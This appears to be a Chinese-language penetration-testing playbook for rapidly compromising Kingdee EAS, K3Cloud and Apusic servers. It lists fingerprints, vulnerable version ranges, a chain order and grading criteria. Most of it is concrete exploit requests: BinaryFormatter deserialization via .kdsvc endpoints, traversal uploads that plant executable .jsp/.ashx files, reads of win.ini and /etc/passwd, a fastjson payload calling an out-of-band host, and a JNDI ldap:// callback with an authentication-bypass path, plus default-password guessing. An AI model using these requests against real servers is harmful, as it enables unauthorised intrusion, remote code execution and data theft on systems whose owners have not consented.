# 快打链产品篇：金蝶（Kingdee EAS / 云星空 K3Cloud / Apusic）

> 来源: round16 外部研究 2026-11-14（原料 research-quickchain-domestic §二（运维工作区 samples））。三条线分开打：**EAS/EAS Cloud**（Java，`/easportal/`、`/plt_portal/`）、**云星空 K/3 Cloud**（.NET，`/K3Cloud/`、`.kdsvc`）、**Apusic 中间件**（管控台 6837-6839）。

## 1. 指纹（三对一）

| 特征 | 判定 | 首打 |
|---|---|---|
| `body="HTML5/content/themes/kdcss.min.css"` / `body="kdUtils"` / `/K3Cloud/` 路径；管理中心默认 **8000/8443** | 云星空 | CommonFileServer 读 → `.kdsvc` 反序列化 → ScpSupRegHandler 上传 |
| `app="Kingdee-EAS"` / `/easportal/`、`/plt_portal/` | EAS | appUtil.jsp fastjson 外带 → uploadLogo/myUploadFile |
| `app="Apusic应用服务器"` / 6837-6839 端口开放 | Apusic 中间件 | loadTree JNDI → V10.0 IIOP |

## 2. 高价值链（形态级）

### 2.1 云星空——.kdsvc BinaryFormatter 反序列化（QVD-2023-14179 / CNVD-2024-13011）
- 接口任选：`POST /K3Cloud/Kingdee.BOS.ServiceFacade.ServicesStub.DevReportService.GetBusinessObjectData.common.kdsvc`（或 `User.UserService.SaveUserPassport` / `ServiceGateway.GetServiceUri` 同后缀）
- 请求：`Content-Type: text/json`，body `{"ap0":"<Base64(BinaryFormatter流)>","format":"3"}`；有回显链加 `cmd` 请求头直接拿命令输出
- **版本区间（判可打性）**：`<6.2.1012.4`；`7.0.352.16 ~ 7.7.0.202111`；`8.0.0.202205 ~ 8.1.0.20221110`
- 判别：回显链响应含命令输出；无回显链只认 OOB 回连（`references/playbooks/oob-detection.md`）；**200 空 body 且无回连=未中（WAF 假页常见，回连流程见 `references/playbooks/oob-detection.md`）**

### 2.2 云星空——ScpSupRegHandler 任意文件上传（QVD-2023-44581）
- `POST /k3cloud/SRM/ScpSupRegHandler`，文件名 `../../../../` 穿越；落地 `GET /K3Cloud/uploadfiles/<name>.ashx`
- 影响 V6.2(含17-12补丁)~V8.1(含23-09补丁)；判别=落地可访问可执行

### 2.3 云星空——CommonFileServer 任意文件读（低门槛信息收集）
- `GET /CommonFileServer/c:/windows/win.ini`（Win）/ `../../etc/passwd`（Linux）；判别 body 含 `[fonts]`/`root:x:0:0`

### 2.4 EAS——appUtil.jsp fastjson 外带确认
- `GET /easportal/tools/appUtil.jsp?list=<URL编码JSON>`，`{"x":{"@type":"java.net.Inet4Address","val":"<OAST>"}}`
- 只认回连；仅 200=页面存在不算

### 2.5 EAS——上传两条
- `POST /plt_portal/setting/uploadLogo.action`（表单 chooseLanguage_top=ch、type=top，文件名 test.jsp、CT image/png）→ 访问 `/portal/res/file/upload/<name>.jsp`
- 备选：`/easportal/buffalo/%2e%2e/cm/myUploadFile.do`（%2e%2e 穿越到 cm 模块）

### 2.6 Apusic——loadTree JNDI + IIOP
- `POST /appmonitor/protect/jndi/loadTree`，`jndiName=ldap://<回连>`；绕权限变体 `POST /admin/;//protect/jndi/loadTree`（QVD-2023-48297，≤V9.0 SP7）
- V10.0 IIOP 反序列化（2025-04 官方公告）：6837/6838/6839 端口暴露即打点（官方修复建议=确认三口只听 127.0.0.1）
- JNDI 类前置：低版本 JDK（高版本默认禁 ldap 远程加载）——无回连先查 JDK 版本线索再判「环境不满足」≠「无漏洞」

### 2.7 其它覆盖面
EAS `HandleKinggridServlet` 认证绕过→RCE（DVB-2024-7844）；`pdfViewLocal.jsp` 文件读；`/easportal/tools/getenvs.jsp` 信息泄露（含系统账号，可解密）。

## 3. 链序

分流（§1）→ 云星空：win.ini 读（拿主机信息+确认版本）→ .kdsvc（有回显优先）→ WAF 拦则 ScpSupRegHandler → EAS：appUtil 回连 → uploadLogo → myUploadFile → Apusic：loadTree（含变体）→ IIOP。
默认/初始口令：星空管理中心与 EAS 均有公开已知的初始口令（值查字典源不内嵌；星空首登强制改密，仅对「装完没登录过」有效）——单发验证即收。

## 4. 判别与定级

| 链 | 算中 | 定级 | 否决 |
|---|---|---|---|
| .kdsvc | 命令回显 / OOB 回连 | 高危 | 200 无回连 |
| ScpSupRegHandler/uploadLogo | 落地可执行 | 高危（静态化=源码泄露降中） | 落地 404 |
| CommonFileServer/pdfViewLocal | 读到系统文件 | 中危 | 固定错误页 |
| appUtil fastjson | OOB 回连 | 高危（版本老时） | 仅 200 |
| loadTree/IIOP | 回连/命令副作用 | 高危 | 高 JDK 无回连=前置不满足（记录条件） |

## 5. 纪律

- 上传先无害标记验证；.kdsvc 的 BinaryFormatter 流**不落库不写死值**（口径同快打链 guide「不写 key 值、不写构造」），现场按目标 build 生成；
- 苍穹/星瀚/KIS 云未检索到公开面——遇这类目标走 EAS 同思路自研，不硬套本篇。
